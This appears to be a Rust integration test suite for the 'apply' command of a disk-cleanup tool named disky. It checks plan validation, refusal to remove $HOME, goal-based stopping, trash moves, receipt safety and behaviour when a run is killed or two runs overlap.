    let text = fs::read_to_string(&plan).unwrap();
    refused(
        &sb,
        &raw(
            "repeated.json",
            text.replacen('{', "{\"kind\":\"plan\",", 1).as_bytes(),
        ),
        "a repeated key",
    );
    // The folders are all still there.
    assert!(a.exists() && b.exists());
}

#[test]
fn a_plan_that_is_too_old_runs_when_the_limit_is_raised_and_a_bad_limit_is_a_usage_error() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let old = sb.edited(&plan, "old", |v| {
        v["created_at"] = json!((chrono::Utc::now() - chrono::Duration::days(10))
            .to_rfc3339_opts(chrono::SecondsFormat::Secs, true));
    });
    let out = sb.dry(&old, &[]);
    assert_eq!(code(&out), 2, "{out:?}");
    assert!(
        problem_title(&out).contains("old"),
        "{}",
        problem_title(&out)
    );
    let out = sb.dry(&old, &["--max-age", "30d"]);
    assert_eq!(code(&out), 0, "{out:?}");
    let out = sb.dry(&plan, &["--max-age", "ten days"]);
    assert_eq!(code(&out), 2, "{out:?}");
    assert!(a.exists());
}

#[test]
fn a_plan_of_a_snapshot_is_as_old_as_its_scan() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    // The same plan, said to come from a snapshot scanned a month ago.
    let edited = sb.edited(&plan, "snap", |v| {
        v["source"] = json!({
            "kind": "snapshot",
            "snapshot": "/x/snap.db",
            "scanned_at": (chrono::Utc::now() - chrono::Duration::days(30))
                .to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
            "targets": ["node_modules"],
        });
        v["bytes_basis"] = json!("snapshot_logical");
    });
    let out = sb.dry(&edited, &[]);
    assert_eq!(code(&out), 2, "{out:?}");
    assert!(problem_title(&out).contains("old"), "{out:?}");
}

/// The plan of `a` made into one that says it comes from a snapshot scanned at
/// `scanned_at`, created at `created_at` (any text).
fn snapshot_plan_dated(sb: &Sandbox, name: &str, created_at: &str, scanned_at: &str) -> PathBuf {
    let a = sb.project(name, MIB);
    let plan = sb.cleanup_plan(name, &[&a]);
    sb.edited(&plan, &format!("{name}-dated"), |v| {
        v["created_at"] = json!(created_at);
        v["source"] = json!({
            "kind": "snapshot",
            "snapshot": "/x/snap.db",
            "scanned_at": scanned_at,
            "targets": ["node_modules"],
        });
        v["bytes_basis"] = json!("snapshot_logical");
    })
}

fn rfc3339_in(days: i64) -> String {
    (chrono::Utc::now() + chrono::Duration::days(days))
        .to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

#[test]
fn every_date_of_a_plan_is_checked_against_the_future_not_only_the_oldest() {
    let sb = Sandbox::new();
    let tree = sb.tree();
    // Dated next year with a scan of today: the oldest date is fine, the other is not.
    let future_plan = snapshot_plan_dated(&sb, "f1", &rfc3339_in(300), &rfc3339_in(0));
    // Created now, but the scan it claims is in the future.
    let future_scan = snapshot_plan_dated(&sb, "f2", &rfc3339_in(0), &rfc3339_in(300));
    for (plan, field) in [(&future_plan, "created_at"), (&future_scan, "scanned_at")] {
        for real in [false, true] {
            let out = if real {
                sb.real(plan, "never", &[], &[])
            } else {
                sb.dry(plan, &[])
            };
            assert_eq!(code(&out), 2, "{field}: {out:?}");
            assert!(out.stdout.is_empty(), "{field}: {out:?}");
            let why = problem_title(&out);
            assert!(why.contains(field) && why.contains("future"), "{why}");
        }
    }
    assert!(sb.work().join("f1/node_modules").exists());
    assert!(sb.work().join("f2/node_modules").exists());
    assert!(!sb.receipt_file("never").exists());
    // Only the two projects the test made were added to the tree.
    assert!(sb.tree().len() > tree.len());
    // The same two plans with sane dates are carried out: the refusal is the dates.
    let fine = snapshot_plan_dated(&sb, "f3", &rfc3339_in(0), &rfc3339_in(0));
    assert_eq!(code(&sb.dry(&fine, &[])), 0);
}

#[test]
fn a_scan_time_that_is_not_a_time_is_refused() {
    let sb = Sandbox::new();
    for (i, bad) in ["yesterday", "", "2026-13-45T99:99:99Z", "1700000000"]
        .into_iter()
        .enumerate()
    {
        let plan = snapshot_plan_dated(&sb, &format!("b{i}"), &rfc3339_in(0), bad);
        for real in [false, true] {
            let out = if real {
                sb.real(&plan, "never", &[], &[])
            } else {
                sb.dry(&plan, &[])
            };
            assert_eq!(code(&out), 2, "{bad:?}: {out:?}");
            assert!(out.stdout.is_empty());
            assert!(problem_title(&out).contains("scanned_at"), "{bad:?}");
        }
        assert!(sb.work().join(format!("b{i}/node_modules")).exists());
    }
    assert!(!sb.receipt_file("never").exists());
}

#[test]
fn a_plan_that_is_not_a_regular_file_or_is_too_big_is_refused_without_hanging() {
    let sb = Sandbox::new();
    // A named pipe nobody writes to: reading it would block for ever.
    let fifo = sb.plans().join("pipe.json");
    let made = Command::new("mkfifo").arg(&fifo).status().unwrap();
    assert!(made.success());
    let mut command = sb.command();
    command
        .arg("apply")
        .arg(&fifo)
        .args(["--apply", "--format", "json"]);
    let out = output_within(command, 20);
    assert_eq!(code(&out), 2, "{out:?}");
    // A folder, and a device.
    for special in [sb.plans(), PathBuf::from("/dev/null")] {
        let out = sb.dry(&special, &[]);
        assert_eq!(code(&out), 2, "{}: {out:?}", special.display());
    }
    // A file bigger than any plan: refused by its size, never read.
    let big = sb.plans().join("big.json");
    let file = fs::File::create(&big).unwrap();
    file.set_len(disky::apply_plan::MAX_PLAN_BYTES + 1).unwrap();
    let out = sb.dry(&big, &[]);
    assert_eq!(code(&out), 2, "{out:?}");
    // A missing plan is not-found.
    let out = sb.dry(&sb.plans().join("nope.json"), &[]);
    assert_eq!(code(&out), 4, "{out:?}");
}

#[test]
fn a_plan_may_not_name_the_home_folder_or_one_that_holds_it() {
    // HOME is itself named like a target.
    let sb = Sandbox::with_home("build");
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let home = sb.home.display().to_string();
    let edited = sb.edited(&plan, "home", |v| {
        v["steps"][0]["path"] = json!(home);
        v["steps"][0]["category"] = json!("build");
    });
    refused(&sb, &edited, "$HOME itself");
    // A folder above HOME, with a target's name.
    let sb = Sandbox::with_home("build/h");
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let above = sb.root.join("build").display().to_string();
    let edited = sb.edited(&plan, "above", |v| {
        v["steps"][0]["path"] = json!(above);
        v["steps"][0]["category"] = json!("build");
    });
    refused(&sb, &edited, "a folder that holds $HOME");
}

#[test]
fn a_plan_may_not_remove_the_folder_it_was_made_from_or_a_step_inside_a_step() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let (plan, _) = sb.goal_plan("goal", 200 * MIB, "205M");
    let a_text = a.display().to_string();
    let edited = sb.edited(&plan, "root", |v| {
        v["source"]["root"] = json!(a_text);
    });
    refused(&sb, &edited, "the folder the plan was made from");
    // A step inside another step, written with the library so the totals add up.
    let inner = a.join("deep/node_modules");
    let mut plan = Plan::parse(&fs::read(&plan).unwrap()).unwrap();
    let mut second = plan.steps[0].clone();
    second.hit.path = inner.display().to_string();
    plan.steps.push(second);
    let file = sb.plans().join("nested.json");
    // `validate` refuses a plan whose totals do not add up: rebuild them.
    plan.totals.steps = 2;
    plan.totals.files *= 2;
    plan.totals.bytes *= 2;
    plan.goal = None;
    plan.left_out = None;
    for s in &mut plan.steps {
        s.adds_expected_freed_bytes = None;
        s.running_expected_freed_bytes = None;
    }
    plan.totals.expected_freed_bytes = None;
    if plan.validate().is_err() {
        // The totals of a plan with unknown space are checked too; the test is
        // about the apply side, so build the plan through the writer instead.
        plan.steps
            .iter_mut()
            .for_each(|s| s.hit.expected_freed_bytes = None);
    }
    plan.validate().unwrap_or_else(|e| panic!("{e}"));
    plan.write_new(&file).unwrap();
    refused(&sb, &file, "a step inside another step");
}

// --- the goal ------------------------------------------------------------------------

const BASE_FREE: u64 = 200 * MIB;

/// Three rebuilt folders of 1, 3 and 5 MiB.
fn three_folders(sb: &Sandbox) -> [PathBuf; 3] {
    [
        sb.project("small", MIB),
        sb.project("medium", 3 * MIB),
        sb.project("large", 5 * MIB),
    ]
}

fn free(n: u64) -> [(&'static str, String); 1] {
    [("DISKY_TEST_FREE_BYTES", n.to_string())]
}

fn real_with_free(sb: &Sandbox, plan: &Path, name: &str, free_now: u64) -> Output {
    let env = free(free_now);
    sb.real(plan, name, &[], &[(env[0].0, env[0].1.as_str())])
}

#[test]
fn a_goal_plan_stops_as_soon_as_the_goal_is_reached_and_says_the_rest_was_not_needed() {
    let sb = Sandbox::new();
    let folders = three_folders(&sb);
    let (plan, value) = sb.goal_plan("goal", BASE_FREE, "206M");
    let steps: Vec<String> = value["steps"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| s["path"].as_str().unwrap().to_string())
        .collect();
    assert!(steps.len() >= 2, "{value}");
    let first_adds = value["steps"][0]["adds_expected_freed_bytes"]
        .as_u64()
        .unwrap();
    let wanted = 206 * MIB;
    // 1. Run it as planned: every step goes and the last reaches the goal.
    let tree = sb.tree();
    let dry = sb.dry(&plan, &[]);
    assert_eq!(code(&dry), 0, "{dry:?}");
    assert_eq!(tree, sb.tree());
    // 2. Space that already came back by other means: after the first step the
    //    goal is reached and the rest is not needed.
    let out = real_with_free(&sb, &plan, "early", wanted - first_adds);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("early"));
    let kinds: Vec<String> = outcomes(&doc).into_iter().map(|(_, o)| o).collect();
    assert_eq!(kinds[0], "removed", "{doc:#}");
    assert!(kinds[1..].iter().all(|k| k == "not_needed"), "{kinds:?}");
    assert_eq!(doc["goal_reached"], true);
    assert!(doc["free_after_bytes"].as_u64().unwrap() >= wanted);
    assert!(doc["goal"]["free_wanted_bytes"] == wanted);
    // What is not needed is still there.
    let gone: Vec<bool> = steps.iter().map(|s| !Path::new(s).exists()).collect();
    assert!(gone[0]);
    assert!(gone[1..].iter().all(|g| !g), "{gone:?}");
    // 3. The goal is already met: nothing is removed at all.
    let before = sb.tree();
    let out = real_with_free(&sb, &plan, "met", wanted);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("met"));
    assert_eq!(
        doc["totals"]["outcomes"]["not_needed"],
        doc["totals"]["steps"]
    );
    assert_eq!(before, sb.tree());
    // 4. As planned, from the start: the rest goes (the first is gone: skipped).
    let out = real_with_free(&sb, &plan, "rest", BASE_FREE + first_adds);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("rest"));
    assert_eq!(doc["goal_reached"], true, "{doc:#}");
    assert_eq!(step(&doc, Path::new(&steps[0]))["reason"], "gone");
    let _ = folders;
}

#[test]
fn a_goal_that_is_missed_says_so_with_numbers_and_exits_8_with_nothing_on_stderr() {
    let sb = Sandbox::new();
    let folders = three_folders(&sb);
    // No set of folders reaches 1000G: the plan is out of reach (exit 8) ...
    let (plan, value) = sb.goal_plan("goal", BASE_FREE, "1000G");
    assert_eq!(value["goal"]["reached"], false);
    // ... and so is the run: it removes what it may, then reports the shortfall.
    let out = real_with_free(&sb, &plan, "missed", BASE_FREE);
    assert_eq!(code(&out), 8, "{out:?}");
    assert!(
        out.stderr.is_empty(),
        "a state: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = sb.report(&out, Some("missed"));
    assert_eq!(doc["goal_reached"], false);
    let freed = 9 * MIB;
    let after = doc["free_after_bytes"].as_u64().unwrap();
    assert!(
        (BASE_FREE + freed..BASE_FREE + freed + 3 * SLACK).contains(&after),
        "{after}"
    );
    assert_eq!(
        doc["shortfall_bytes"].as_u64().unwrap(),
        1000 * 1024 * MIB - after
    );
    assert_eq!(doc["totals"]["outcomes"]["removed"], 3);
    for f in &folders {
        assert!(!f.exists());
    }
    let text = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .env("DISKY_TEST_FREE_BYTES", BASE_FREE.to_string())
        .output()
        .unwrap();
    assert_eq!(
        code(&text),
        0,
        "a dry run reports, it does not miss anything"
    );
}

#[test]
fn a_goal_run_says_in_text_what_it_freed_and_whether_the_goal_was_reached() {
    let sb = Sandbox::new();
    three_folders(&sb);
    let (plan, _) = sb.goal_plan("goal", BASE_FREE, "206M");
    let out = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "text", "--receipt"])
        .arg(sb.receipt_file("t"))
        .env("DISKY_TEST_FREE_BYTES", BASE_FREE.to_string())
        .output()
        .unwrap();
    assert_eq!(code(&out), 0, "{out:?}");
    let text = String::from_utf8(out.stdout).unwrap();
    assert!(text.contains("goal reached"), "{text}");
    assert!(text.contains("Receipt:"), "{text}");
    assert!(
        text.contains("an estimate") || text.contains("also changes for other reasons"),
        "{text}"
    );
    assert!(text.contains("back with: npm ci"), "{text}");
}

#[test]
fn a_reversible_run_with_a_goal_is_a_usage_error() {
    let sb = Sandbox::new();
    three_folders(&sb);
    let (plan, _) = sb.goal_plan("goal", BASE_FREE, "206M");
    let before = sb.tree();
    let out = sb.real(&plan, "r", &["--reversible"], &[]);
    assert_eq!(code(&out), 2, "{out:?}");
    assert_eq!(before, sb.tree());
}

// --- trash --------------------------------------------------------------------------

#[test]
fn reversible_moves_the_folders_to_the_trash_and_the_receipt_says_so() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let out = sb.real(&plan, "r", &["--reversible"], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    assert_eq!(doc["removal"], "trash");
    let s = step(&doc, &a);
    assert_eq!(s["outcome"], "trashed");
    let moved = PathBuf::from(s["moved_to"].as_str().unwrap());
    assert!(moved.starts_with(sb.home.join(".Trash")), "{moved:?}");
    assert!(moved.join("big.bin").exists());
    assert!(!a.exists());
    assert_eq!(doc["totals"]["outcomes"]["trashed"], 1);
    // `--reversible` needs `--apply`, like `cleanup`.
    let out = sb.dry(&plan, &["--reversible"]);
    assert_eq!(code(&out), 2);
}

// --- failures in a step -------------------------------------------------------------

#[test]
fn a_folder_that_cannot_be_removed_fails_or_stops_half_way_and_the_rest_goes_on() {
    if is_root() {
        common::skip("read-only folders: root ignores permissions");
        return;
    }
    let sb = Sandbox::new();
    let stuck = sb.project("stuck", MIB);
    let fine = sb.project("fine", MIB);
    // A folder inside it that cannot lose its entries.
    let locked = stuck.join("locked");
    fs::create_dir_all(&locked).unwrap();
    fs::write(locked.join("file"), vec![1u8; 4096]).unwrap();
    fs::set_permissions(&locked, fs::Permissions::from_mode(0o555)).unwrap();
    let plan = sb.cleanup_plan("p", &[&stuck, &fine]);
    let out = sb.real(&plan, "r", &[], &[]);
    fs::set_permissions(&locked, fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(code(&out), 3, "{out:?}");
    let doc = sb.report(&out, Some("r"));
    let s = step(&doc, &stuck);
    let outcome = s["outcome"].as_str().unwrap();
    assert!(outcome == "partial" || outcome == "failed", "{s}");
    assert!(
        s["detail"]
            .as_str()
            .unwrap()
            .to_lowercase()
            .contains("permission"),
        "{s}"
    );
    if outcome == "partial" {
        assert!(s["bytes_removed"].as_u64().unwrap() > 0);
    }
    assert!(
        stuck.exists() && locked.join("file").exists(),
        "permissions are never forced"
    );
    assert!(!fine.exists(), "the other step went on");
    assert_eq!(step(&doc, &fine)["outcome"], "removed");
    assert!(String::from_utf8_lossy(&out.stderr).contains("failed"));
}

// --- the receipt -------------------------------------------------------------------------

#[test]
fn a_receipt_that_exists_is_never_replaced_and_nothing_is_removed() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let receipt = sb.receipt_file("r");
    fs::write(&receipt, "precious").unwrap();
    let before = sb.tree();
    let out = sb.real(&plan, "r", &[], &[]);
    assert_eq!(code(&out), 3, "{out:?}");
    assert_eq!(fs::read_to_string(&receipt).unwrap(), "precious");
    assert_eq!(before, sb.tree());
    // Nor does it follow a link to where it should not write.
    let target = sb.root.join("outside-target");
    symlink(&target, sb.receipt_file("link")).unwrap();
    let out = sb.real(&plan, "link", &[], &[]);
    assert_eq!(code(&out), 3, "{out:?}");
    assert!(!target.exists());
    assert!(a.exists());
}

#[test]
fn a_receipt_that_cannot_be_written_stops_the_run_before_it_starts() {
    if is_root() {
        common::skip("unwritable folder: root ignores permissions");
        return;
    }
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    fs::set_permissions(sb.receipts(), fs::Permissions::from_mode(0o555)).unwrap();
    let out = sb.real(&plan, "r", &[], &[]);
    fs::set_permissions(sb.receipts(), fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(code(&out), 3, "{out:?}");
    assert!(problem_title(&out).contains("nothing was removed"));
    assert!(a.exists());
    // A folder that does not exist is the same.
    let mut command = sb.command();
    command
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "json", "--receipt"])
        .arg(sb.root.join("no/such/folder/r.jsonl"));
    let out = command.output().unwrap();
    assert_eq!(code(&out), 3, "{out:?}");
    assert!(a.exists());
}

#[test]
fn a_receipt_inside_a_folder_the_plan_removes_is_refused() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let before = sb.tree();
    for inside in [a.join("r.jsonl"), a.join("deep/r.jsonl")] {
        fs::create_dir_all(inside.parent().unwrap()).ok();
        let before = if inside.parent() == Some(a.as_path()) {
            before.clone()
        } else {
            sb.tree()
        };
        let mut command = sb.command();
        command
            .arg("apply")
            .arg(&plan)
            .args(["--apply", "--format", "json", "--receipt"])
            .arg(&inside);
        let out = command.output().unwrap();
        assert_eq!(code(&out), 2, "{out:?}");
        assert!(
            problem_title(&out).contains("inside"),
            "{}",
            problem_title(&out)
        );
        assert!(!inside.exists());
        assert_eq!(before, sb.tree());
    }
    // Through a link: the same folder by another name.
    let alias = sb.root.join("alias");
    symlink(&a, &alias).unwrap();
    let mut command = sb.command();
    command
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "json", "--receipt"])
        .arg(alias.join("r.jsonl"));
    let out = command.output().unwrap();
    assert_eq!(code(&out), 2, "{out:?}");
    assert!(a.join("big.bin").exists());
}

#[test]
fn with_too_little_room_for_the_receipt_nothing_is_removed() {
    // The nearest thing to a full disk an ordinary user can make: a process that
    // may not write a file bigger than 512 bytes. The first line of the receipt
    // does not fit, and that is written before the first removal.
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let mut command = Command::new("sh");
    command
        .arg("-c")
        .arg("trap '' XFSZ; ulimit -f 1; exec \"$0\" apply \"$@\"")
        .arg(disky_bin())
        .arg(&plan)
        .args(["--apply", "--format", "json", "--receipt"])
        .arg(sb.receipt_file("small2"))
        .env("HOME", &sb.home)
        .env("XDG_DATA_HOME", sb.root.join("data"))
        .env("DISKY_CONFIG_PATH", sb.root.join("config/config.toml"));
    let out = output_within(command, 60);
    assert_eq!(code(&out), 3, "{out:?}");
    assert!(
        problem_title(&out).contains("nothing was removed"),
        "{}",
        problem_title(&out)
    );
    assert!(a.exists() && b.exists());
    assert!(
        !sb.receipt_file("small2").exists(),
        "no half receipt is left"
    );
}

#[test]
fn a_receipt_line_that_cannot_be_written_stops_the_run_and_says_which_step() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let c = sb.project("c", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b, &c]);
    // Line 1 is `begin`, 2 `step_started`, 3 `step_finished`: the 4th (step 1
    // about to go) fails. Step 0 went, steps 1 and 2 are untouched.
    let out = sb.real(&plan, "r", &[], &[("DISKY_TEST_RECEIPT_FAIL_AFTER", "3")]);
    assert_eq!(code(&out), 3, "{out:?}");
    let doc = sb.report(&out, None);
    assert_eq!(doc["stopped"], "receipt_write_failed");
    let kinds: Vec<String> = outcomes(&doc).into_iter().map(|(_, o)| o).collect();
    assert_eq!(kinds, ["removed", "not_run", "not_run"]);
    assert!(!a.exists() && b.exists() && c.exists());
    let stderr = problem_title(&out);
    assert!(stderr.contains("step 1"), "{stderr}");
    assert!(stderr.contains("nothing more was removed"), "{stderr}");
    // The file is true up to its last line.
    let bytes = fs::read(sb.receipt_file("r")).unwrap();
    sb.schema.check_file(&bytes);
    let folded = Receipt::from_journal(&bytes).unwrap();
    assert_eq!(folded.steps[0].outcome.as_str(), "removed");
    assert_eq!(folded.steps[1].outcome.as_str(), "not_run");

    // A failing write of the line AFTER a removal: the folder is gone, the file
    // says `interrupted` for it, the run stops, and stderr says so.
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let out = sb.real(&plan, "r", &[], &[("DISKY_TEST_RECEIPT_FAIL_AFTER", "2")]);
    assert_eq!(code(&out), 3, "{out:?}");
    assert!(!a.exists() && b.exists());
    let doc = sb.report(&out, None);
    assert_eq!(step(&doc, &a)["outcome"], "removed");
    let folded = Receipt::from_journal(&fs::read(sb.receipt_file("r")).unwrap()).unwrap();
    assert_eq!(folded.steps[0].outcome.as_str(), "interrupted");
}

#[test]
fn the_default_receipt_is_a_new_file_next_to_the_snapshots() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let plan = sb.cleanup_plan("p", &[&a]);
    let out = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "json"])
        .output()
        .unwrap();
    assert_eq!(code(&out), 0, "{out:?}");
    let doc: Value = serde_json::from_slice(&out.stdout).unwrap();
    let path = PathBuf::from(doc["receipt_path"].as_str().unwrap());
    // Next to the snapshots: XDG_DATA_HOME on Linux, ~/Library on macOS.
    assert!(path.starts_with(&sb.root), "{path:?}");
    assert!(!path.starts_with(sb.work()), "{path:?}");
    assert!(path.parent().unwrap().ends_with("receipts"));
    let name = path.file_name().unwrap().to_str().unwrap();
    assert!(
        name.starts_with("apply-") && name.ends_with(".jsonl"),
        "{name}"
    );
    assert!(name.contains(&doc["plan"]["sha256"].as_str().unwrap()[..8]));
    let bytes = fs::read(&path).unwrap();
    sb.schema.check_file(&bytes);
    // A second run in the same instant never collides: the name has milliseconds.
    let out = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "json"])
        .output()
        .unwrap();
    assert_eq!(code(&out), 0, "{out:?}");
}

// --- killed in the middle -----------------------------------------------------------

/// Start `apply` with a pause point, wait until it is there, kill it with
/// SIGKILL, and return the receipt file's folded content.
fn killed_at(sb: &Sandbox, plan: &Path, point: &str) -> Receipt {
    let mark = sb.root.join(format!("mark-{point}").replace(':', "-"));
    let mut child = Running(
        sb.command()
            .arg("apply")
            .arg(plan)
            .args(["--apply", "--format", "json", "--receipt"])
            .arg(sb.receipt_file("killed"))
            .env("DISKY_TEST_APPLY_PAUSE", point)
            .env("DISKY_TEST_APPLY_PAUSE_MARK", &mark)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap(),
    );
    let deadline = Instant::now() + Duration::from_secs(60);
    while !mark.exists() {
        assert!(Instant::now() < deadline, "the run never reached {point}");
        if let Some(status) = child.0.try_wait().unwrap() {
            panic!("the run ended ({status}) before {point}");
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    child.0.kill().unwrap();
    child.0.wait().unwrap();
    let bytes = fs::read(sb.receipt_file("killed")).unwrap();
    sb.schema.check_file(&bytes);
    Receipt::from_journal(&bytes).unwrap()
}

fn kinds(receipt: &Receipt) -> Vec<&'static str> {
    receipt.steps.iter().map(|s| s.outcome.as_str()).collect()
}

#[test]
fn a_run_killed_between_two_steps_leaves_a_receipt_that_says_where_it_stopped() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let c = sb.project("c", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b, &c]);
    let receipt = killed_at(&sb, &plan, "finished:0");
    assert!(!receipt.complete);
    assert_eq!(kinds(&receipt), ["removed", "not_run", "not_run"]);
    assert!(!a.exists() && b.exists() && c.exists());
    assert!(receipt.steps[0].free_after_bytes.is_some());
}

#[test]
fn a_run_killed_while_removing_a_folder_says_it_was_being_removed() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let c = sb.project("c", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b, &c]);
    // After the line "about to remove step 1" is on disk, before the removal.
    let receipt = killed_at(&sb, &plan, "started:1");
    assert!(!receipt.complete);
    assert_eq!(kinds(&receipt), ["removed", "interrupted", "not_run"]);
    assert!(!a.exists());
    // What the run knew about the folder it was removing is kept.
    assert!(receipt.steps[1].expected_freed_bytes.is_some());
    assert!(receipt.steps[1].free_before_bytes.is_some());
    assert!(receipt.steps[1].started_at.is_some() && receipt.steps[1].ended_at.is_none());
    // The folder was untouched here; the receipt only says it may not be.
    assert!(b.exists() && c.exists());
}

#[test]
fn a_second_run_after_a_kill_in_the_middle_of_a_folder_finishes_or_keeps_it_and_says_what_to_do() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let c = sb.project("c", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b, &c]);
    // Killed with step 1 (b) started. The kill is before the removal here, so
    // make the folder look as a removal stopped half way would leave it:
    // some files gone. A removal walks the folder in no fixed order, so both
    // shapes are possible: npm's evidence file already gone, or still there.
    let first = killed_at(&sb, &plan, "started:1");
    assert_eq!(kinds(&first), ["removed", "interrupted", "not_run"]);
    fs::remove_file(b.join(".package-lock.json")).unwrap();
    fs::remove_file(c.join("big.bin")).unwrap();
    let out = sb
        .command()
        .arg("apply")
        .arg(&plan)
        .args(["--apply", "--format", "text", "--receipt"])
        .arg(sb.receipt_file("second"))
        .output()
        .unwrap();
    assert_eq!(code(&out), 0, "{out:?}");
    let text = String::from_utf8(out.stdout).unwrap();
    // a: already gone. b: no evidence left, so it is KEPT, never guessed at.
    assert!(b.join("big.bin").exists(), "{text}");
    assert!(text.contains("unknown_origin"), "{text}");
    assert!(text.contains("remove it yourself"), "{text}");
    assert!(text.contains("`interrupted`"), "{text}");
    // c: evidence still there, so the rest of it is removed as usual.
    assert!(!c.exists(), "{text}");
    let folded = Receipt::from_journal(&fs::read(sb.receipt_file("second")).unwrap()).unwrap();
    assert_eq!(kinds(&folded), ["skipped", "skipped", "removed"]);
    // The first receipt still says what it said.
    let again = Receipt::from_journal(&fs::read(sb.receipt_file("killed")).unwrap()).unwrap();
    assert_eq!(kinds(&again), ["removed", "interrupted", "not_run"]);
}

// --- two runs at once ---------------------------------------------------------------------

#[test]
fn two_runs_at_once_in_one_home_the_second_exits_6_and_removes_nothing() {
    let sb = Sandbox::new();
    let a = sb.project("a", MIB);
    let b = sb.project("b", MIB);
    let plan = sb.cleanup_plan("p", &[&a, &b]);
    let mark = sb.root.join("mark-first");
    let mut first = Running(
        sb.command()
            .arg("apply")
            .arg(&plan)
            .args(["--apply", "--format", "json", "--receipt"])
            .arg(sb.receipt_file("first"))
            .env("DISKY_TEST_APPLY_PAUSE", "started:0")
            .env("DISKY_TEST_APPLY_PAUSE_MARK", &mark)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap(),
    );
    let deadline = Instant::now() + Duration::from_secs(60);
    while !mark.exists() {
        assert!(Instant::now() < deadline);
        std::thread::sleep(Duration::from_millis(20));
    }
    let tree = sb.tree();
    let out = sb.real(&plan, "second", &[], &[]);
    assert_eq!(code(&out), 6, "{out:?}");
    assert!(
        problem_title(&out).contains("another"),
        "{}",
        problem_title(&out)
    );
    assert_eq!(tree, sb.tree());
    assert!(!sb.receipt_file("second").exists());
    // A dry run does not need the lock.
    assert_eq!(code(&sb.dry(&plan, &[])), 0);
    first.0.kill().unwrap();
    first.0.wait().unwrap();
    // The lock went with the process: the next run works.
    let out = sb.real(&plan, "third", &[], &[]);
    assert_eq!(code(&out), 0, "{out:?}");
    assert!(!a.exists() && !b.exists());
}

// --- the schema ----------------------------------------------------------------------------

#[test]
fn disky_schema_prints_the_receipt_schema_and_describes_the_command() {
    let sb = Sandbox::new();
    let out = sb.command().args(["schema", "--receipt"]).output().unwrap();
    assert_eq!(code(&out), 0);
    let printed: Value = serde_json::from_slice(&out.stdout).unwrap();
    let file: Value = serde_json::from_str(
        &fs::read_to_string(
            Path::new(env!("CARGO_MANIFEST_DIR")).join("schema/receipt.schema.json"),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(printed, file);
    let out = sb
        .command()
        .args(["schema", "--receipt", "--plan"])
        .output()
        .unwrap();
    assert_eq!(code(&out), 2);
    let out = sb.command().arg("schema").output().unwrap();
    let all: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(all["receipt_schema"], file);
    let apply = all["commands"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["name"] == "apply")
        .expect("`disky schema` lists the apply command");
    for flag in ["apply", "reversible", "receipt", "exclude", "max_age"] {
        assert!(apply["args"].get(flag).is_some(), "{flag}");
    }
}
